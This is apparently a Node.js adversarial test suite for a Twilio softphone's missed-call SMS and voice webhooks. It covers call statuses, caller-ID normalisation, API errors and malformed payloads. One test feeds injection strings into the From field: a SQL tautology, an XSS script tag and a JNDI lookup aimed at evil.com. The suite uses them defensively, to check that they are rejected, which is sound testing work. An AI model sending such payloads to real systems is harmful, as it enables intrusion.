import assert from 'node:assert';
import { onRequestPost as statusPost, onRequestOptions as statusOptions } from '../functions/api/call-status.js';
import { onRequestPost as voicePost, onRequestOptions as voiceOptions } from '../functions/api/voice.js';

const baseEnv = {
  TWILIO_ACCOUNT_SID: 'ACadversarial0000000000000000000',
  TWILIO_API_KEY: 'SKadversarial000000000000000000000',
  TWILIO_API_SECRET: 'adversarialsecret000000000000000',
  TWILIO_CALLER_ID: '+15550001111',
  DEFAULT_CLIENT_IDENTITY: 'agent-1',
  MISSED_CALL_SMS_BODY: 'Adversarial Test SMS: We missed your call.',
};

let interceptedFetches = [];
let fetchHandler = null;

globalThis.fetch = async (url, options) => {
  interceptedFetches.push({ url, options });
  if (fetchHandler) {
    return fetchHandler(url, options);
  }
  return {
    ok: true,
    status: 201,
    json: async () => ({ sid: 'SMtest123', status: 'queued' }),
  };
};

function createCtx(bodyObj, headers = {}, env = baseEnv, method = 'POST', url = 'https://softphone.test/api/call-status') {
  let body;
  const contentType = headers['content-type'] || 'application/x-www-form-urlencoded';
  
  if (contentType === 'application/x-www-form-urlencoded') {
    body = new URLSearchParams(bodyObj).toString();
  } else if (contentType === 'application/json') {
    body = typeof bodyObj === 'string' ? bodyObj : JSON.stringify(bodyObj);
  } else {
    body = bodyObj;
  }

  const req = new Request(url, {
    method,
    headers: { 'content-type': contentType, ...headers },
    body,
  });

  return { request: req, env };
}

async function runAdversarialTests() {
  console.log('🔥 STARTING COMPREHENSIVE ADVERSARIAL QA TEST SUITE 🔥\n');

  let passedTests = 0;
  let totalTests = 0;

  function recordPass(testName) {
    passedTests++;
    totalTests++;
    console.log(`  ✅ PASS: ${testName}`);
  }

  // =========================================================================
  // CATEGORY 1: Completed calls NEVER dispatch SMS
  // =========================================================================
  console.log('--- Suite 1: Verification that completed calls NEVER trigger SMS ---');

  {
    // 1.1 Standard completed dial status
    interceptedFetches = [];
    const ctx = createCtx({ DialCallStatus: 'completed', From: '+15559998888', To: '+15550001111' });
    const res = await statusPost(ctx);
    const xml = await res.text();
    assert.strictEqual(interceptedFetches.length, 0);
    assert.strictEqual(res.status, 200);
    assert.ok(xml.includes('<Response/>'));
    recordPass('DialCallStatus="completed" dispatches 0 SMS and returns empty <Response/>');
  }

  {
    // 1.2 Uppercase / whitespace ' COMPLETED '
    interceptedFetches = [];
    const ctx = createCtx({ DialCallStatus: ' COMPLETED ', From: '+15559998888', To: '+15550001111' });
    const res = await statusPost(ctx);
    const xml = await res.text();
    assert.strictEqual(interceptedFetches.length, 0);
    assert.strictEqual(res.status, 200);
    assert.ok(xml.includes('<Response/>'));
    recordPass('DialCallStatus=" COMPLETED " (case/whitespace insensitivity) dispatches 0 SMS');
  }

  {
    // 1.3 CallStatus='completed' fallback when DialCallStatus is omitted
    interceptedFetches = [];
    const ctx = createCtx({ CallStatus: 'completed', From: '+15559998888', To: '+15550001111' });
    const res = await statusPost(ctx);
    const xml = await res.text();
    assert.strictEqual(interceptedFetches.length, 0);
    assert.strictEqual(res.status, 200);
    assert.ok(xml.includes('<Response/>'));
    recordPass('CallStatus="completed" without DialCallStatus dispatches 0 SMS');
  }

  // =========================================================================
  // CATEGORY 2: Unexpected or In-Progress DialCallStatus values
  // =========================================================================
  console.log('\n--- Suite 2: Unexpected & in-progress Call Status handling ---');

  {
    // 2.1 in-progress status
    interceptedFetches = [];
    const ctx = createCtx({ DialCallStatus: 'in-progress', From: '+15559998888', To: '+15550001111' });
    const res = await statusPost(ctx);
    const xml = await res.text();
    assert.strictEqual(interceptedFetches.length, 0);
    assert.strictEqual(res.status, 200);
    assert.ok(xml.includes('<Response/>'));
    recordPass('DialCallStatus="in-progress" returns fallback <Response/> and dispatches 0 SMS');
  }

  {
    // 2.2 ringing status
    interceptedFetches = [];
    const ctx = createCtx({ DialCallStatus: 'ringing', From: '+15559998888', To: '+15550001111' });
    const res = await statusPost(ctx);
    const xml = await res.text();
    assert.strictEqual(interceptedFetches.length, 0);
    assert.strictEqual(res.status, 200);
    assert.ok(xml.includes('<Response/>'));
    recordPass('DialCallStatus="ringing" returns fallback <Response/> and dispatches 0 SMS');
  }

  {
    // 2.3 completely random unrecognized string
    interceptedFetches = [];
    const ctx = createCtx({ DialCallStatus: 'some-malicious-unknown-status', From: '+15559998888' });
    const res = await statusPost(ctx);
    const xml = await res.text();
    assert.strictEqual(interceptedFetches.length, 0);
    assert.strictEqual(res.status, 200);
    assert.ok(xml.includes('<Response/>'));
    recordPass('DialCallStatus="some-malicious-unknown-status" returns fallback <Response/> without crashing');
  }

  // =========================================================================
  // CATEGORY 3: Malformed, Null, Empty, and Non-PSTN Caller IDs (From)
  // =========================================================================
  console.log('\n--- Suite 3: Malformed, empty, and non-PSTN From caller IDs ---');

  {
    // 3.1 From is completely empty string
    interceptedFetches = [];
    const ctx = createCtx({ DialCallStatus: 'no-answer', From: '', To: '+15550001111' });
    const res = await statusPost(ctx);
    const xml = await res.text();
    assert.strictEqual(interceptedFetches.length, 0);
    assert.strictEqual(res.status, 200);
    assert.ok(xml.includes('<Record action="/api/voicemail"'));
    recordPass('Empty From="" skips caller SMS and provides voicemail recording prompt');
  }

  {
    // 3.2 Caller field is used instead of From
    interceptedFetches = [];
    const ctx = createCtx({ DialCallStatus: 'no-answer', Caller: '+14155552671', To: '+15550001111' });
    const res = await statusPost(ctx);
    const xml = await res.text();
    assert.strictEqual(interceptedFetches.length, 1);
    assert.strictEqual(res.status, 200);
    const params = new URLSearchParams(interceptedFetches[0].options.body);
    assert.strictEqual(params.get('To'), '+14155552671');
    assert.ok(xml.includes('We have sent you a text message'));
    recordPass('Fallback to Caller parameter works when From is absent');
  }

  {
    // 3.3 Anonymous / restricted / private caller strings
    const nonPstnCallers = ['anonymous', 'Anonymous', 'RESTRICTED', 'Unknown', 'private', '+1', '12345', '+12345678901234567'];
    for (const caller of nonPstnCallers) {
      interceptedFetches = [];
      const ctx = createCtx({ DialCallStatus: 'no-answer', From: caller, To: '+15550001111' });
      const res = await statusPost(ctx);
      const xml = await res.text();
      assert.strictEqual(interceptedFetches.length, 0, `Expected 0 SMS for caller "${caller}"`);
      assert.ok(xml.includes('<Record action="/api/voicemail"'));
    }
    recordPass(`Rejected non-PSTN callers safely (${nonPstnCallers.join(', ')})`);
  }

  {
    // 3.4 Simulator / Client identities
    const clientIdentities = ['client:agent-1', 'client:alice', 'sim_browser_user', 'SIM_TEST'];
    for (const caller of clientIdentities) {
      interceptedFetches = [];
      const ctx = createCtx({ DialCallStatus: 'busy', From: caller, To: '+15550001111' });
      const res = await statusPost(ctx);
      const xml = await res.text();
      assert.strictEqual(interceptedFetches.length, 0);
      assert.ok(xml.includes('<Record action="/api/voicemail"'));
    }
    recordPass('Internal client: and sim_ identities safely skipped');
  }

  {
    // 3.5 Injection payloads in From field
    const injectionStrings = ["' OR '1'='1", '<script>alert("xss")</script>', '${jndi:ldap://evil.com}'];
    for (const payload of injectionStrings) {
      interceptedFetches = [];
      const ctx = createCtx({ DialCallStatus: 'no-answer', From: payload });
      const res = await statusPost(ctx);
      assert.strictEqual(interceptedFetches.length, 0);
      assert.strictEqual(res.status, 200);
    }
    recordPass('SQL/XSS/Command injection payloads in From field safely rejected');
  }

  // =========================================================================
  // CATEGORY 4: International Numbers with Formatting
  // =========================================================================
  console.log('\n--- Suite 4: International phone numbers with spaces, brackets, dashes ---');

  {
    // 4.1 UK Number: +44 20 7946 0991
    interceptedFetches = [];
    const ctx = createCtx({ DialCallStatus: 'no-answer', From: '+44 20 7946 0991', To: '+15550001111' });
    const res = await statusPost(ctx);
    assert.strictEqual(interceptedFetches.length, 1);
    const params = new URLSearchParams(interceptedFetches[0].options.body);
    assert.strictEqual(params.get('To'), '+442079460991');
    recordPass('UK international number (+44 20 7946 0991) formatted correctly to +442079460991');
  }

  {
    // 4.2 France Number with dashes: +33-1-42-68-55-55
    interceptedFetches = [];
    const ctx = createCtx({ DialCallStatus: 'canceled', From: '+33-1-42-68-55-55', To: '+15550001111' });
    const res = await statusPost(ctx);
    assert.strictEqual(interceptedFetches.length, 1);
    const params = new URLSearchParams(interceptedFetches[0].options.body);
    assert.strictEqual(params.get('To'), '+33142685555');
    recordPass('France international number with dashes (+33-1-42-68-55-55) formatted to +33142685555');
  }

  {
    // 4.3 Japan Number with parentheses: +81 (3) 1234-5678
    interceptedFetches = [];
    const ctx = createCtx({ DialCallStatus: 'busy', From: '+81 (3) 1234-5678', To: '+15550001111' });
    const res = await statusPost(ctx);
    assert.strictEqual(interceptedFetches.length, 1);
    const params = new URLSearchParams(interceptedFetches[0].options.body);
    assert.strictEqual(params.get('To'), '+81312345678');
    recordPass('Japan international number with parentheses (+81 (3) 1234-5678) formatted to +81312345678');
  }

  {
    // 4.4 US Standard with punctuation: (415) 555-0199
    interceptedFetches = [];
    const ctx = createCtx({ DialCallStatus: 'no-answer', From: '(415) 555-0199', To: '+15550001111' });
    const res = await statusPost(ctx);
    assert.strictEqual(interceptedFetches.length, 1);
    const params = new URLSearchParams(interceptedFetches[0].options.body);
    assert.strictEqual(params.get('To'), '+14155550199');
    recordPass('US 10-digit with parens/dashes "(415) 555-0199" normalized to +14155550199');
  }

  // =========================================================================
  // CATEGORY 5: Missing / Invalid Twilio Credentials and API Errors
  // =========================================================================
  console.log('\n--- Suite 5: Resilience against missing credentials and Twilio API errors ---');

  {
    // 5.1 Missing TWILIO_ACCOUNT_SID
    interceptedFetches = [];
    const envNoSid = { ...baseEnv, TWILIO_ACCOUNT_SID: '' };
    const ctx = createCtx({ DialCallStatus: 'no-answer', From: '+14155552671' }, {}, envNoSid);
    const res = await statusPost(ctx);
    const xml = await res.text();
    assert.strictEqual(interceptedFetches.length, 0);
    assert.strictEqual(res.status, 200);
    assert.ok(xml.includes('<Record action="/api/voicemail"'));
    recordPass('Missing TWILIO_ACCOUNT_SID skips SMS gracefully without 500 error or crash');
  }

  {
    // 5.2 Missing TWILIO_API_KEY & TWILIO_ACCOUNT_SID
    interceptedFetches = [];
    const envNoKeys = { ...baseEnv, TWILIO_ACCOUNT_SID: '', TWILIO_API_KEY: '', TWILIO_API_SECRET: '' };
    const ctx = createCtx({ DialCallStatus: 'no-answer', From: '+14155552671' }, {}, envNoKeys);
    const res = await statusPost(ctx);
    assert.strictEqual(interceptedFetches.length, 0);
    assert.strictEqual(res.status, 200);
    recordPass('Missing all Twilio keys skips SMS gracefully');
  }

  {
    // 5.3 Missing TWILIO_CALLER_ID but To is provided
    interceptedFetches = [];
    const envNoCallerId = { ...baseEnv, TWILIO_CALLER_ID: '' };
    const ctx = createCtx({ DialCallStatus: 'no-answer', From: '+14155552671', To: '+15558889999' }, {}, envNoCallerId);
    const res = await statusPost(ctx);
    assert.strictEqual(interceptedFetches.length, 1);
    const params = new URLSearchParams(interceptedFetches[0].options.body);
    assert.strictEqual(params.get('From'), '+15558889999');
    recordPass('Fallback from missing TWILIO_CALLER_ID to request "To" phone number succeeds');
  }

  {
    // 5.4 Twilio API returns HTTP 401 Unauthorized
    interceptedFetches = [];
    fetchHandler = async () => ({
      ok: false,
      status: 401,
      json: async () => ({ code: 20003, message: 'Authentication Error - No credentials found' }),
    });
    const ctx = createCtx({ DialCallStatus: 'no-answer', From: '+14155552671', To: '+15550001111' });
    const res = await statusPost(ctx);
    assert.strictEqual(interceptedFetches.length, 1);
    assert.strictEqual(res.status, 200, 'Webhook should still return 200 TwiML response to Twilio Voice');
    const xml = await res.text();
    assert.ok(xml.includes('<Say>'));
    recordPass('Twilio API 401 Unauthorized handled gracefully without crashing webhook');
    fetchHandler = null; // reset
  }

  {
    // 5.5 Twilio API returns HTTP 400 (e.g. landline unable to receive SMS)
    interceptedFetches = [];
    fetchHandler = async () => ({
      ok: false,
      status: 400,
      json: async () => ({ code: 21614, message: 'To number is not a valid mobile number' }),
    });
    const ctx = createCtx({ DialCallStatus: 'no-answer', From: '+14155552671', To: '+15550001111' });
    const res = await statusPost(ctx);
    assert.strictEqual(interceptedFetches.length, 1);
    assert.strictEqual(res.status, 200);
    recordPass('Twilio API 400 (landline error 21614) handled gracefully');
    fetchHandler = null; // reset
  }

  {
    // 5.6 Twilio API network connection exception / fetch rejection
    interceptedFetches = [];
    fetchHandler = async () => {
      throw new Error('ECONNRESET connection reset by peer');
    };
    const ctx = createCtx({ DialCallStatus: 'no-answer', From: '+14155552671', To: '+15550001111' });
    const res = await statusPost(ctx);
    assert.strictEqual(interceptedFetches.length, 1);
    assert.strictEqual(res.status, 200);
    const xml = await res.text();
    assert.ok(xml.includes('<Say>'));
    recordPass('Twilio API network exception caught gracefully without uncaught rejection');
    fetchHandler = null; // reset
  }

  // =========================================================================
  // CATEGORY 6: Malformed Payload & Content-Type Variations
  // =========================================================================
  console.log('\n--- Suite 6: Request payload format robustness ---');

  {
    // 6.1 Malformed JSON payload
    interceptedFetches = [];
    const ctx = createCtx('{ this is not valid json! }', { 'content-type': 'application/json' });
    const res = await statusPost(ctx);
    assert.strictEqual(res.status, 200);
    recordPass('Malformed JSON body handled safely via fallback');
  }

  {
    // 6.2 URL Query Parameter fallback when body is empty
    interceptedFetches = [];
    const ctx = {
      request: new Request('https://softphone.test/api/call-status?DialCallStatus=no-answer&From=%2B14155552671&To=%2B15550001111', {
        method: 'POST',
        headers: { 'content-type': 'text/plain' },
        body: '',
      }),
      env: baseEnv,
    };
    const res = await statusPost(ctx);
    assert.strictEqual(interceptedFetches.length, 1);
    const params = new URLSearchParams(interceptedFetches[0].options.body);
    assert.strictEqual(params.get('To'), '+14155552671');
    recordPass('Query parameter fallback in URL parses correctly when body is non-form/plain');
  }

  // =========================================================================
  // CATEGORY 7: Voice.js Routing Verification
  // =========================================================================
  console.log('\n--- Suite 7: /api/voice dial action consistency ---');

  {
    // 7.1 When destination is empty
    const ctx = createCtx({ To: '' }, {}, baseEnv, 'POST', 'https://softphone.test/api/voice');
    const res = await voicePost(ctx);
    const xml = await res.text();
    assert.ok(xml.includes('No destination was provided. Goodbye.'));
    assert.ok(!xml.includes('/api/call-status'));
    recordPass('/api/voice with empty To cleanly terminates');
  }

  {
    // 7.2 Outbound call to international number has NO action="/api/call-status"
    const ctx = createCtx({ To: '+44 20 7946 0991', From: 'agent-1' }, {}, baseEnv, 'POST', 'https://softphone.test/api/voice');
    const res = await voicePost(ctx);
    const xml = await res.text();
    assert.ok(xml.includes('<Number>+442079460991</Number>'));
    assert.ok(!xml.includes('action="/api/call-status"'), 'Outbound calls must not attach missed call action');
    recordPass('/api/voice outbound to international number dials PSTN directly without missed call action');
  }

  {
    // 7.3 Inbound call to Twilio number attaches action="/api/call-status" with POST and timeout="20"
    const ctx = createCtx({ To: '+15550001111', From: '+44 20 7946 0991' }, {}, baseEnv, 'POST', 'https://softphone.test/api/voice');
    const res = await voicePost(ctx);
    const xml = await res.text();
    assert.ok(xml.includes('action="/api/call-status"'));
    assert.ok(xml.includes('method="POST"'));
    assert.ok(xml.includes('timeout="20"'));
    assert.ok(xml.includes('<Client>agent-1</Client>'));
    recordPass('/api/voice inbound to TWILIO_CALLER_ID forwards to Client with action="/api/call-status"');
  }

  console.log(`\n=================================================================`);
  console.log(`🏆 ALL ADVERSARIAL QA TESTS PASSED! (${passedTests}/${totalTests} tests succeeded)`);
  console.log(`=================================================================\n`);
}

runAdversarialTests().catch((err) => {
  console.error('\n❌ ADVERSARIAL TEST FAILED:', err);
  process.exit(1);
});
